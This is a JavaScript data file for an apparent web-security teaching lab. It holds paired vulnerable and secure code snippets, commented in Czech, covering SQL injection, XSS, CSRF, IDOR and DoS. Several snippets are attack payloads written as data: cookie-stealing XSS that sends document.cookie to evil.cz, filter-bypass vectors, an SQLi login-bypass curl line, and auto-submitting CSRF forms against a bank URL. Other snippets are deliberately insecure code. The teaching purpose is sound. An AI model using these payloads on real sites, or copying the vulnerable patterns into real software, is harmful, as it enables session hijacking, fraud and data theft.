/* ============================================================================
   data/codeSnippets.js — the exact insecure & secure reference code to DISPLAY,
   reproduced faithfully from the thesis (Takhle.docx). Code comments stay in
   Czech, exactly as in the thesis. These are shown as syntax-highlighted panels;
   their behaviour is simulated in JS by engine/simBackend.js.

   Lightly trimmed to the security-relevant core where the original PHP block was
   long, but never altered in substance.
   ========================================================================== */
var SecurityLab = (window.SecurityLab = window.SecurityLab || {});

SecurityLab.snippets = {
  /* ===================== 1 · SQL INJECTION ============================== */
  sqli: {
    concatLogin: { lang: 'php', code:
`<?php
// ZRANITELNÝ KÓD – přímá konkatenace uživatelského vstupu do SQL příkazu
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users
          WHERE username = '" . $username . "'
          AND   password = '" . $password . "'";
$result = mysqli_query($conn, $query);
if (mysqli_num_rows($result) > 0) {
    // Přihlášení úspěšné – bez ohledu na heslo
}
?>` },

    clientValidation: { lang: 'html', code:
`<!-- Validace na straně klienta – obejde se přímým HTTP požadavkem -->
<script>
function validateInput() {
  const u = document.getElementById('username').value;
  // Tato kontrola chrání pouze nezkušené uživatele, nikdy útočníka
  if (u.includes("'") || u.includes(";") || u.toLowerCase().includes("or")) {
    alert('Vstup obsahuje nepřípustné znaky!');
    return false;
  }
  return true;
}
</script>
<!-- curl -X POST .../login.php -d "username=admin'--&password=cokoliv" -->` },

    manualEscape: { lang: 'php', code:
`<?php
// ZRANITELNÉ jako primární obrana – ruční escapování speciálních znaků
$username = addslashes($_POST['username']);
$query = "SELECT * FROM users WHERE username = '$username'";
// Selhává u vícebajtových znakových sad, nechrání identifikátory ani čísla
// a stačí jediný opomenutý vstup, aby zranitelnost zůstala plně funkční.
?>` },

    overPrivileged: { lang: 'sql', code:
`-- ZRANITELNÝ NÁVRH – aplikační účet s nadměrnými právy
GRANT ALL PRIVILEGES ON *.* TO 'webapp_user'@'localhost';
-- Při zneužití SQLi může útočník mazat tabulky (DROP), měnit schéma (ALTER)
-- nebo číst soubory na serveru (FILE).` },

    verboseError: { lang: 'php', code:
`<?php
// ZRANITELNÉ – detailní chyba databáze odeslaná do prohlížeče
$result = mysqli_query($conn, $query) or die(mysqli_error($conn));
// Útočníkovi prozradí syntaxi dotazu, názvy tabulek, verzi DBMS i cestu k souborům.
?>` },

    inputValidation: { lang: 'php', code:
`<?php
// Serverová validace s allow-list přístupem
$user_id = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT, [
    'options' => ['min_range' => 1, 'max_range' => PHP_INT_MAX]
]);
if ($user_id === false || $user_id === null) {
    http_response_code(400);
    exit('Neplatný požadavek.');
}
$email = filter_input(INPUT_POST, 'email', FILTER_VALIDATE_EMAIL);
?>` },

    prepared: { lang: 'php', code:
`<?php
$options = [
    PDO::ATTR_ERRMODE          => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_EMULATE_PREPARES => false, // skutečná parametrizace na serveru
];
$pdo = new PDO($dsn, DB_USER, DB_PASS, $options);

// KROK 1: SQL struktura se zástupnými symboly – server ji zkompiluje, nevykoná
$stmt = $pdo->prepare(
    "SELECT id, username, password_hash, role
     FROM users WHERE username = :username AND is_active = 1"
);
// KROK 2: hodnoty se dosadí do zkompilované struktury výhradně jako data
$stmt->execute([':username' => $username]);
$user = $stmt->fetch();
if ($user && password_verify($password, $user['password_hash'])) {
    session_regenerate_id(true);
    $_SESSION['user_id'] = $user['id'];
}
?>` },

    storedProc: { lang: 'sql', code:
`-- Definice stored procedure v MySQL
DELIMITER //
CREATE PROCEDURE GetUserByUsername(IN p_username VARCHAR(100))
BEGIN
    -- Parametr p_username je vždy traktován jako data, nikoli jako SQL kód
    SELECT id, username, email, role
    FROM users WHERE username = p_username AND is_active = 1;
END //
DELIMITER ;
-- Volání z PHP: $pdo->prepare("CALL GetUserByUsername(:username)")` },

    genericError: { lang: 'php', code:
`<?php
// BEZPEČNÉ – detaily chyby jen do logu, uživateli generická hláška
try {
    $stmt = $pdo->prepare($sql);
    $stmt->execute($params);
} catch (PDOException $e) {
    // Interní detail (dotaz, tabulka, DBMS) zůstává na serveru
    error_log('DB chyba: ' . $e->getMessage());
    http_response_code(500);
    exit('Došlo k chybě. Zkuste to prosím později.');
}
?>` },

    leastPriv: { lang: 'sql', code:
`-- Vytvoření vyhrazeného aplikačního účtu (princip nejnižšího oprávnění)
CREATE USER 'webapp_user'@'localhost' IDENTIFIED BY 'dostatecne_silne_heslo';
-- Udělení pouze nezbytných datových oprávnění nad konkrétní databází
GRANT SELECT, INSERT, UPDATE, DELETE ON app_database.* TO 'webapp_user'@'localhost';
-- Explicitní odepření strukturálních a systémových práv
REVOKE ALL PRIVILEGES ON *.* FROM 'webapp_user'@'localhost';
GRANT SELECT, INSERT, UPDATE, DELETE ON app_database.* TO 'webapp_user'@'localhost';
FLUSH PRIVILEGES;` }
  },

  /* ===================== 2 · XSS ======================================= */
  xss: {
    directOutput: { lang: 'php', code:
`<?php
// results.php – ZRANITELNÁ implementace
// Vstup z URL parametru je přímo vložen do HTML odpovědi
$query = $_GET['q'];
?>
<h2>Výsledky hledání pro: <?php echo $query; ?></h2>
<!-- Pokud $query obsahuje HTML/JS, prohlížeč jej vykoná -->` },

    wrongContext: { lang: 'php', code:
`<?php
// htmlspecialchars() správně ochrání HTML tělo...
$safe = htmlspecialchars($username, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
?>
<p>Vítej, <?php echo $safe; ?>!</p>
<script>
    // ZRANITELNÉ – HTML escapování nestačí pro JavaScript kontext
    var user = '<?php echo $safe; ?>';
    // Útočník zadá:  '; alert(document.cookie);//
    // Výsledek:      var user = ''; alert(document.cookie);//';
</script>` },

    dangerousDom: { lang: 'js', code:
`// ZRANITELNÝ kód – innerHTML interpretuje obsah jako HTML
const attackerData = location.hash.substring(1); // data z URL fragmentu
document.getElementById('output').innerHTML = decodeURIComponent(attackerData);

// ZRANITELNÉ – document.write() rekonstruuje dokument včetně skriptů
document.write('<p>Hledali jste: ' + location.search + '</p>');
// ZRANITELNÉ – eval() vykoná libovolný řetězec jako JavaScript
eval(location.hash.replace('#', ''));` },

    denyList: { lang: 'html', code:
`<!-- Tyto vektory nepotřebují <script> tag – deny-list je obejde -->
<img src="x" onerror="alert(document.cookie)">
<svg onload="fetch('https://evil.cz/?c='+document.cookie)">
<body onpageshow="alert(1)">
<details open ontoggle="alert(1)">
<!-- Rozdělení komentářem / HTML entity obejdou i sofistikovanější filtr -->
<img src="x" on<!---->error="alert(1)">` },

    noHttpOnly: { lang: 'js', code:
`// Payload dostupný útočníkovi po úspěšném XSS – bez příznaku HttpOnly
new Image().src = 'https://evil.cz/steal?session=' + document.cookie;
// Bez HttpOnly je session cookie čitelná z JavaScriptu = převzetí relace.` },

    inputSanitize: { lang: 'php', code:
`<?php
// Ošetření vstupu pro pole, kde HTML není očekáváno
$raw = $_POST['username'] ?? '';
$normalized = mb_convert_encoding($raw, 'UTF-8', 'UTF-8'); // normalizace
$stripped = strip_tags($normalized);                       // sanitizace
// Validace: allow-list – jméno smí obsahovat jen písmena, mezery a pomlčky
if (!preg_match('/^[\\p{L}\\s\\-]{2,60}$/u', $stripped)) {
    http_response_code(400);
    exit('Neplatný formát jména.');
}
// Pro bohatý HTML obsah použijte DOMPurify, ne strip_tags().
?>` },

    outputEncoding: { lang: 'php', code:
`<?php
// Kontextové escapování výstupu – primární obrana proti XSS
$safe_comment = htmlspecialchars($user_comment, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
// JavaScript kontext: json_encode() s příslušnými flagy
$safe_for_js  = json_encode($username, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP);
?>
<p><?php echo $safe_comment; ?></p>          <!-- HTML tělo -->
<script>
    const username = <?php echo $safe_for_js; ?>; // JS kontext
</script>
<!-- Bezpečné DOM API: element.textContent = userInput; (nikdy innerHTML) -->` },

    csp: { lang: 'php', code:
`<?php
// Content Security Policy – doplňková vrstva (ne primární obrana)
header("Content-Security-Policy: " .
    "default-src 'self'; " .
    "script-src 'self'; " .       // zakázán inline JS i externí skripty
    "object-src 'none'; " .
    "base-uri 'self';"
);
// I při přehlédnuté XSS zranitelnosti CSP zabrání spuštění vloženého skriptu (injection).
?>` },

    httpOnly: { lang: 'php', code:
`<?php
// Bezpečná konfigurace session cookies – před session_start()
session_set_cookie_params([
    'secure'   => true,   // odesílat pouze přes HTTPS
    'httponly' => true,   // zakázat přístup přes document.cookie
    'samesite' => 'Lax',  // ochrana proti CSRF (viz kap. 2.3)
]);
session_start();
session_regenerate_id(true); // obrana proti session fixation
?>` }
  },

  /* ===================== 3 · CSRF ===================================== */
  csrf: {
    cookieOnly: { lang: 'php', code:
`<?php
// change-email.php – ZRANITELNÁ serverová implementace
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /login.php'); exit; }
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $new_email = $_POST['email'] ?? '';
    // Aplikace ověřuje POUZE přítomnost session – žádný CSRF token
    $stmt = $pdo->prepare("UPDATE users SET email = ? WHERE id = ?");
    $stmt->execute([$new_email, $_SESSION['user_id']]);
    echo 'E-mailová adresa byla změněna.';
}
?>` },

    getState: { lang: 'html', code:
`<!-- Triviální CSRF přes <img> – nevyžaduje formulář ani JavaScript -->
<!-- Prohlížeč načte "obrázek" a odešle GET požadavek s cookies uživatele -->
<img src="https://bank.com/transfer.php?to=utocnik&amount=100000"
     width="0" height="0">
<!-- Operace měnící stav přes GET porušují sémantiku HTTP. -->` },

    noToken: { lang: 'html', code:
`<!-- Podvržená stránka útočníka – evil.cz/attack.html -->
<body onload="document.forms[0].submit()">
  <form action="https://bank.com/transfer.php" method="POST">
    <input type="hidden" name="to" value="utocnik">
    <input type="hidden" name="amount" value="100000">
  </form>
</body>
<!-- Bez CSRF tokenu lze každý formulář zreplikovat – všechny parametry jsou známé. -->` },

    badSameSite: { lang: 'php', code:
`<?php
// ZRANITELNÉ – session cookie bez atributu SameSite (nebo SameSite=None)
setcookie('PHPSESSID', $id, ['samesite' => 'None']);
// Prohlížeč pak cookie přikládá ke VŠEM cross-site požadavkům,
// čímž útočník získává volný přístup k plné funkci session.
?>` },

    noOrigin: { lang: 'php', code:
`<?php
// ZRANITELNÉ – server vůbec nekontroluje původ požadavku
// Hlavičky Origin / Referer u cross-site požadavku přitom prozrazují,
// že požadavek nepochází z vlastní domény aplikace.
$new_email = $_POST['email'];      // zpracováno bez ověření zdroje
?>` },

    token: { lang: 'php', code:
`<?php
// Synchronizer Token Pattern – primární obrana proti CSRF
function csrf_generate_token(): string {
    if (empty($_SESSION['csrf_token'])) {
        // kryptograficky bezpečný zdroj entropie (CSPRNG)
        $_SESSION['csrf_token'] = bin2hex(random_bytes(32)); // 256 bitů
    }
    return $_SESSION['csrf_token'];
}
function csrf_verify_token(): bool {
    $form = $_POST['csrf_token'] ?? '';
    $sess = $_SESSION['csrf_token'] ?? '';
    // hash_equals() – časově konstantní porovnání (odolnost vůči timing útoku)
    return !empty($sess) && hash_equals($sess, $form);
}
// Ověření je první operace – PŘED jakýmkoliv zpracováním stavu:
if (!csrf_verify_token()) { http_response_code(403); exit('Neplatný token.'); }
?>` },

    sameSite: { lang: 'php', code:
`<?php
// Atribut SameSite – nativní ochrana na úrovni přenosu cookie
session_set_cookie_params([
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Strict', // cookie se nepřiloží při žádném cross-site požadavku
]);
session_start();
?>` },

    originCheck: { lang: 'php', code:
`<?php
// Ověření hlaviček Origin / Referer – doplňková vrstva
function verify_request_origin(string $expected_host): bool {
    if (!empty($_SERVER['HTTP_ORIGIN'])) {
        return parse_url($_SERVER['HTTP_ORIGIN'], PHP_URL_HOST) === $expected_host;
    }
    if (!empty($_SERVER['HTTP_REFERER'])) {
        return parse_url($_SERVER['HTTP_REFERER'], PHP_URL_HOST) === $expected_host;
    }
    return false; // konzervativně: chybí-li obě hlavičky, odmítnout
}
if (!verify_request_origin('bank.com')) { http_response_code(403); exit; }
?>` },

    httpMethod: { lang: 'php', code:
`<?php
// Správné použití HTTP metod – odmítnutí GET pro state-changing endpoint
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405); // 405 Method Not Allowed
    header('Allow: POST');
    exit('Tato operace vyžaduje metodu POST.');
}
// Eliminuje útoky přes <img>, <link> a skryté <iframe> (jen GET).
?>` }
  },

  /* ===================== 4 · BAC / IDOR =============================== */
  bacidor: {
    noOwnership: { lang: 'php', code:
`<?php
// invoice.php?id=42 – ZRANITELNÉ: dotaz vyhledá záznam POUZE podle ID z URL
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /login.php'); exit; }
$invoice_id = (int) ($_GET['id'] ?? 0);
// Neověřuje se, zda faktura patří přihlášenému uživateli
$stmt = $pdo->prepare("SELECT * FROM invoices WHERE id = ?");
$stmt->execute([$invoice_id]);
$invoice = $stmt->fetch(PDO::FETCH_ASSOC);
// Změnou id=42 na id=43 útočník přečte fakturu jiného zákazníka.
?>` },

    sequentialId: { lang: 'html', code:
`<!-- ID je viditelné a předvídatelné (sekvenční auto-increment) -->
<form method="GET" action="/document.php">
    <input type="hidden" name="id" value="137">
    <button type="submit">Zobrazit dokument</button>
</form>
<!-- Útočník iteruje: id=136, id=135, ... přes všechny záznamy v databázi -->` },

    exposedId: { lang: 'php', code:
`<?php
// Přímé vystavení interního primárního klíče v URL / API odpovědi
echo json_encode(['user_id' => 1025, 'invoice_id' => 42]);
// Klient se dozví typ identifikátoru, rozsah platných hodnot i rychlost růstu DB.
// Interní identifikátory mají zůstat ve vnitřní vrstvě aplikace.
?>` },

    roleOnly: { lang: 'php', code:
`<?php
// ZRANITELNÉ – ověření role bez ověření vlastnictví záznamu
session_start();
if (($_SESSION['role'] ?? '') !== 'customer') { http_response_code(403); exit; }
// Uživatel má roli 'customer' – ale čí objednávku chce vidět? Aplikace se neptá.
$order_id = (int) ($_GET['order_id'] ?? 0);
$stmt = $pdo->prepare("SELECT * FROM orders WHERE id = ?");
$stmt->execute([$order_id]); // vrátí objednávku KOHOKOLIV
?>` },

    noApiAuth: { lang: 'php', code:
`<?php
// api/get-message.php – ZRANITELNÝ API endpoint (volán AJAXem)
session_start();
// Vývojář zapomněl přidat autorizační kontrolu – endpoint je přístupný komukoliv
$msg_id = (int) ($_GET['msg_id'] ?? 0);
$stmt = $pdo->prepare("SELECT sender, recipient, body FROM messages WHERE id = ?");
$stmt->execute([$msg_id]);
echo json_encode($stmt->fetch(PDO::FETCH_ASSOC)); // soukromá zpráva kohokoliv
?>` },

    ownership: { lang: 'php', code:
`<?php
session_start();
$invoice_id     = (int) ($_GET['id'] ?? 0);
$logged_user_id = (int) $_SESSION['user_id']; // identita VŽDY ze session, nikdy z URL
// BEZPEČNÉ: dotaz kombinuje ID faktury A ID uživatele ze session
$stmt = $pdo->prepare(
    "SELECT id, invoice_number, amount, created_at
     FROM invoices WHERE id = :invoice_id AND user_id = :user_id"
);
$stmt->execute([':invoice_id' => $invoice_id, ':user_id' => $logged_user_id]);
$invoice = $stmt->fetch(PDO::FETCH_ASSOC);
if (!$invoice) { http_response_code(404); exit('Požadovaný záznam nebyl nalezen.'); }
?>` },

    uuid: { lang: 'php', code:
`<?php
// Náhrada sekvenčních identifikátorů za nepředvídatelné UUID v4
function generate_uuid_v4(): string {
    $data = random_bytes(16);                       // 128 bitů z CSPRNG
    $data[6] = chr((ord($data[6]) & 0x0f) | 0x40);  // verze 4
    $data[8] = chr((ord($data[8]) & 0x3f) | 0x80);  // varianta RFC 4122
    return vsprintf('%s%s-%s-%s-%s-%s%s%s', str_split(bin2hex($data), 4));
}
// UUID je doplňková vrstva, NIKOLIV náhrada autorizační kontroly:
// podmínka AND user_id = :user_id musí zůstat v dotazu vždy.
?>` },

    leastPrivApp: { lang: 'php', code:
`<?php
// Centralizovaná autorizační kontrola – princip nejnižšího oprávnění
function authorize(string $required_permission): void {
    session_start();
    if (!isset($_SESSION['user_id'])) { http_response_code(401); exit; }
    $role_permissions = [
        'customer' => ['invoice.read', 'invoice.create', 'profile.edit'],
        'admin'    => ['invoice.read', 'invoice.delete', 'user.manage'],
    ];
    $allowed = $role_permissions[$_SESSION['role'] ?? ''] ?? [];
    if (!in_array($required_permission, $allowed, true)) {
        http_response_code(403);
        exit('Přístup odepřen: nedostatečná oprávnění.');
    }
}
authorize('user.manage'); // na začátku admin endpointu, PŘED zpracováním
?>` }
  },

  /* ===================== 5 · DoS / DDoS =============================== */
  dos: {
    unboundedQuery: { lang: 'php', code:
`<?php
// search.php?q=a&limit=999999 – ZRANITELNÁ implementace vyhledávání
$query = $_GET['q'] ?? '';
$limit = $_GET['limit'] ?? 100; // klient diktuje počet záznamů – bez ověření
$stmt = $pdo->prepare("SELECT * FROM products WHERE name LIKE ? LIMIT ?");
$stmt->execute(['%' . $query . '%', (int) $limit]);
// Útočník zadá limit=999999 a server načte a JSON-serializuje statisíce řádků
echo json_encode($stmt->fetchAll(PDO::FETCH_ASSOC));
?>` },

    noRateLimit: { lang: 'php', code:
`<?php
// ZRANITELNÉ – žádné sledování frekvence požadavků
// Jakýkoliv klient může endpoint opakovat neomezeně rychle.
$report = generate_expensive_report(); // nákladná operace bez jakéhokoliv limitu
echo $report;
// Agresivní opakování vyčerpá CPU, paměť i fond databázových spojení.
?>` },

    noInputLimit: { lang: 'php', code:
`<?php
// search.php – ZRANITELNÉ: žádné omezení velikosti vstupu
$q = $_POST['q'] ?? '';        // klient pošle libovolně velký vstup
// Server alokuje paměť úměrnou velikosti vstupu – bez horní hranice.
// Obří tělo požadavku (stovky MB) vyčerpá dostupnou RAM.
$results = search_products($q);
echo json_encode($results);
?>` },

    noTimeout: { lang: 'php', code:
`<?php
// ZRANITELNÉ – databázové připojení a dotaz bez nastaveného timeoutu
$pdo = new PDO($dsn, $user, $pass); // bez PDO::ATTR_TIMEOUT
$pdo->query($slowQuery);            // může blokovat vlákno neomezeně dlouho
// Server čeká i na nedokončený požadavek (Slowloris) – vlákna se vyčerpají.
?>` },

    syncHeavy: { lang: 'php', code:
`<?php
// ZRANITELNÉ – výpočetně nákladná operace synchronně v rámci HTTP požadavku
$pdf = generate_large_pdf_report($data); // blokuje vlákno po celou dobu běhu
send_bulk_emails($recipients);
// Každá paralelní instance spotřebuje jedno vlákno → vyčerpání a nedostupnost.
// Řešením je přesun do asynchronních front (job queues).
?>` },

    validateInput: { lang: 'php', code:
`<?php
// BEZPEČNÉ: omezení velikosti a složitosti vstupu
// Globálně v php.ini:  post_max_size = 2M;  max_input_vars = 1000;
$q = trim($_REQUEST['q'] ?? '');
if (mb_strlen($q) > 100) {              // maximální délka dotazu
    http_response_code(413); exit('Vstup překračuje povolenou velikost.');
}
$limit = (int) ($_GET['limit'] ?? 20);
if ($limit > 1000) {                    // horní hranice počtu výsledků
    http_response_code(413); exit('Příliš velký rozsah.');
}
?>` },

    rateLimit: { lang: 'php', code:
`<?php
// Rate limiting na úrovni aplikace – posuvné časové okno
function rate_limit_check(string $endpoint, int $max = 10, int $win = 60): bool {
    $now = time(); $key = 'rl_' . $endpoint;
    if (!isset($_SESSION[$key])) $_SESSION[$key] = ['count' => 0, 'start' => $now];
    $r = &$_SESSION[$key];
    if (($now - $r['start']) > $win) { $r['count'] = 0; $r['start'] = $now; }
    $r['count']++;
    return $r['count'] <= $max;
}
if (!rate_limit_check('export', 5, 60)) {
    http_response_code(429); // Too Many Requests
    header('Retry-After: 60');
    exit('Překročen limit požadavků.');
}
?>` },

    pagination: { lang: 'php', code:
`<?php
// search.php – BEZPEČNÉ: pevný horní limit a stránkování (vynuceno serverem)
const MAX_RESULTS_PER_PAGE = 50;  // absolutní horní limit – nikdy nepřekročitelný
const DEFAULT_PAGE_SIZE    = 20;
$requested = (int) ($_GET['limit'] ?? DEFAULT_PAGE_SIZE);
// Klíčové: hodnota je oříznuta na povolené maximum – limit=999999 neprojde
$limit  = max(1, min($requested, MAX_RESULTS_PER_PAGE));
$offset = (max(1, (int) ($_GET['page'] ?? 1)) - 1) * $limit;
$stmt = $pdo->prepare(
    "SELECT id, name, price FROM products WHERE name LIKE :q
     ORDER BY name ASC LIMIT :limit OFFSET :offset"
);
$stmt->bindValue(':limit', $limit, PDO::PARAM_INT);
$stmt->execute();
?>` },

    timeout: { lang: 'php', code:
`<?php
// Timeouty na databázová spojení a zpracování požadavků
$pdo = new PDO($dsn, DB_USER, DB_PASS, [
    PDO::ATTR_ERRMODE          => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_TIMEOUT          => 5, // max 5 s na navázání spojení
]);
// Maximální čas konkrétního dotazu (chrání před zaseknutým dotazem)
$pdo->exec("SET SESSION MAX_EXECUTION_TIME = 3000"); // 3 s
// Spolu s HTTP timeoutem eliminuje i Slowloris – nedokončené spojení je uzavřeno.
?>` }
  }
};
